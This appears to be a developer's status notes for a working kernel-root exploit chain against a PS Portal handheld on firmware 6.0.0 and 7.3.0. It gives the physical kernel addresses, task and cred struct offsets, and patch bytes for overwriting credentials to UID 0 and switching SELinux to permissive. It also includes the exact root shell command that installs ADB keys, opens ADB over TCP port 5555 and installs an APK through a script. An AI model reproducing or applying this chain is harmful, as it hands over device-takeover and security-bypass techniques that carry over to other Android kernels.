# MYROOT / kernel-root status — 7.3.0 / 6.0.0 (updated Dec 25 2026)

## State: COMPLETE — ROOT + ADB + AUTOMATIC VULCAN LAUNCHER validated on PS Portal 6.0.0

End-to-end chain proven on-device on **FW 6.0.0** (2026-12-25, `--fw73 --apk`):
`ARB_READ → dex launch → s2 → cred-patch (UID 0) → SELinux Permissive (u8) →
clone → execve → root child → adb_keys + ctl.restart adbd → rc.sh (shell ctx)
→ flip forbid_installapk → /data/local/tmp/l.apk → pm install → am start Vulcan
→ ADB TCP 5555.` See `VALIDATION_6_0_0.md`; raw logs in `build/validation/`.

Earlier 7.3.0 proof (Dec 24 ~05:23): `adb connect 192.168.137.218:5555` →
`product:bengal_515`, `adb shell id` → `uid=2000(shell) context=kernel`.
`adb root` denied (production build) — kernel-root path is orthogonal and works.

## Critical fixes from the 6.0.0 validation (Dec 25 2026)

1. **SELinux: 1-byte `strb`, not 4-byte `str`.** `struct selinux_state` is
   `__randomize_layout`; on this kernel physical `0x42cbd8b8` is the enforcing
   byte (`getenforce` -> Permissive when written as u8 0). The old
   `*(u32*)0x42cbd8b8 = 0` also wiped `checkreqprot`/`initialized`:
   `dmesg`: `SELinux: security_sid_to_context_core: called before initial
   load_policy on unknown SID 1343`; new files unlabeled; PackageManager
   `Failed to restorecon` -> `Failed rename`
   (`INSTALL_FAILED_INSUFFICIENT_STORAGE: Failed rename`). Use
   `*(volatile u8*)0x42cbd8b8 = 0`. (`0x42cbd8b8+1` was NOT needed here.)
2. **`Can't find service: package/activity` + `PMRC=20` is SELinux, not a
   `system_server` crash.** The rc.sh shell inherits `u:r:usbd:s0` from the
   stage2 command; `servicemanager` denies `service_manager find` for
   `package_service`/`activity_service` (`avc: denied { find } ... name=package
   scontext=u:r:usbd:s0 tcontext=u:object_r:package_service:s0
   tclass=service_manager permissive=0`). `adb shell` is `u:r:shell:s0` and is
   allowed. Fix: rc.sh starts with
   `echo -n u:r:shell:s0 > /proc/self/attr/current` before `pm`/`am`; end of
   rc.sh re-arms ADB in `adbd` (setprop port) and `usbd` (ctl.restart adbd).
3. **Launcher APK path:** download to `/data/local/tmp/l.apk` + `chmod 644`;
   `pm install` refuses paths under the qmaster app data dir.
4. **Binary patch (no clang/LLVM on this PC):** `myroot_s2.bin` / `myroot.elf`
   patched in-place at s2 offset `0x460` (`str wzr` `0xb901611f` -> `strb wzr`
   `0x3905811f`); `pad[6]` at `0x68c` first byte `0x01` -> `0x0b` keeps
   **b64=30580**. `myroot_v267_final.c` matches (`volatile u8*`, pad `0x0b`);
   `python 7_3_0_WIP/patch_dex.py --check` -> sync OK.
5. **Default 5.1.0 `--apk` chain did not root 6.0.0**; use `--fw73 --apk`.
6. **Robustness (build 04:45:34):** rc.sh waits up to 15 s for the `package`
   service and retries `pm install` up to 3× (2 s apart) before the `cmd
   package install -S` fallback; rc.sh writing is chunked to stay under the
   0x700-char `runShellCmd` limit. Post-exploit JS is slim (`sleep 12` + 5 greps
   + port prop; ~60 GPU `runShellCmd` diagnostics removed; rc.sh `/rb` is the
   primary telemetry). “Done” is no longer painted because Vulcan is launched
   while the WebView is still sleeping — success = Vulcan foreground + ADB 5555
   + `/rb` `Success PMRC=0 AMRC=0`. Cold-boot validation: **2/3 PASS**; failure
   was native landing (`raw.root.markers s2=1`, no `/launcher.apk`, no ADB) —
   reboot the Portal and retry.

## The two fixes that broke the deadlock (Dec 24 ~04:40–05:25)

1. **execve EFAULT** — clone child's execve("/system/bin/sh", argv) returned
   -EFAULT because the path/argv strings lived in `.rodata` inside the
   injected dex region — kernel's strncpy_from_user faulted on them in the
   child's COW mm. FIX: copy path/"-c"/command onto the child STACK
   (char pbuf[]="/system/bin/sh", cbuf[], mbuf[512]) before execve.
   Diagnosed via CH/XE markers + errno hex print (ph()).

2. **setprop denied from platform_app ctx** — `service.adb.tcp.port`/`ctl.*`
   check caller SELinux CONTEXT even as root/permissive. FIX: setcon first:
   `echo -n u:r:adbd:s0>/proc/self/attr/current;setprop service.adb.tcp.port 5555`
   `echo -n u:r:usbd:s0>/proc/self/attr/current;setprop ctl.restart adbd`
   Also: `ctl.start` is a NO-OP when init.svc.adbd=running (stale) — use
   `ctl.restart` so init respawns adbd AFTER tcp.port exists.

## Final child command (mbuf stack copy, current patched version)

```
echo -1000>/proc/self/oom_score_adj;echo R>rc_out.txt;id>>rc_out.txt;
cp adbkey.pub /data/misc/adb/adb_keys;chmod 644 /data/misc/adb/adb_keys;
echo -n u:r:adbd:s0>/proc/self/attr/current;setprop service.adb.tcp.port 5555;
echo -n u:r:usbd:s0>/proc/self/attr/current;setprop ctl.restart adbd;sh rc.sh;
<42 trailing spaces keep the string at 339 bytes>
```

The earlier ADB-only command ended with `sleep 1;pidof adbd>>rc_out.txt;chmod
644 rc_out.txt`; it was replaced by `sh rc.sh;` (same 339-byte length) so the
root child runs the JS-written `rc.sh` (flip `forbid_installapk`,
`/data/local/tmp/l.apk`, `pm install`, `am start`, exfil `/rb`, ADB re-arm).

s2=2120, b64=30580 (v267 + 6.0.0 fixes). Verified on 6.0.0: `FORBID=1`,
`DLRC=0 SIZE=883875`, `Success`, `PMRC=0`, `AMRC=0`, Vulcan foreground, ADB
5555; `rcout` checks `pmrc0=0 success=0 amrc0=0`.

## Key addresses (7.3.0)

- `init_task` phys `0x42b61280` (swapper comm +0x7a8 = "swapper/")
- `selinux_enforcing` phys `0x42cbd8b8` — write **u8 0** (`strb`), **never u32**
  (struct is `__randomize_layout`; u32 also clears `initialized` →
  `Failed rename`; see Critical fixes above)
- DELTA `0xffffff7fc0000000` (VA = PA + DELTA)
- `g_r` = `g_b+0x7cc4`; PTE template `g_b+0x98b8`; alias `*(g_b+0x98b0)+0x10000`
- task: tasks.next +0x4d0, prev +0x4d8, pid +0x5d8, cred +0x790, comm +0x7a8
- cred: uids +0x04..0x20, caps +0x28..0x48 (×5 u64 = 0x1ffffffffff)
- adbd binary: `/apex/com.android.adbd/bin/adbd` (NOT /system/bin)
- adb_keys target: `/data/misc/adb/adb_keys`

## g_r mprotect toggle (root cause of old alternating crashes)

`g_r` ends with `csinc x2,x8,xzr,eq` (`0x9a9f0502`) toggling PROT_RW↔READ
every call. Patch to `mov x2,#3` (`0xd2800062`) BEFORE first `rp()` + icache
flush. Then one-shot `mprotect(226)` RW alias persists.

## Marker/intermittency notes

- `uid0` cred-write lands ~1-in-3 runs (phys writeback race vs getuid read);
  chain otherwise reliable: S2→OK→FK→C2→C3→SID→AB→DN.
- Silent runs (s2=1, zero markers) cluster — retry; device-state degrades
  after ~10 hits → reboot Portal to reset GPU/driver state.
- `runShellCmd` = uid 10059 always (jsuid=1 confirmed) — only s2-forked
  child inherits root cred. hubPowerCtrl is chmod 777 (any uid, NOT a root
  indicator).
- s2 landing rate: keep ≤ ~2060B where possible (larger builds observed
  landing less often — inconclusive, ~5-sample).
- `pad[1..79]` tunes b64 via gzip size; proven band ~30476–30616.
- Marker greps must be anchored (`^CH$`) — substring matches false-positive.
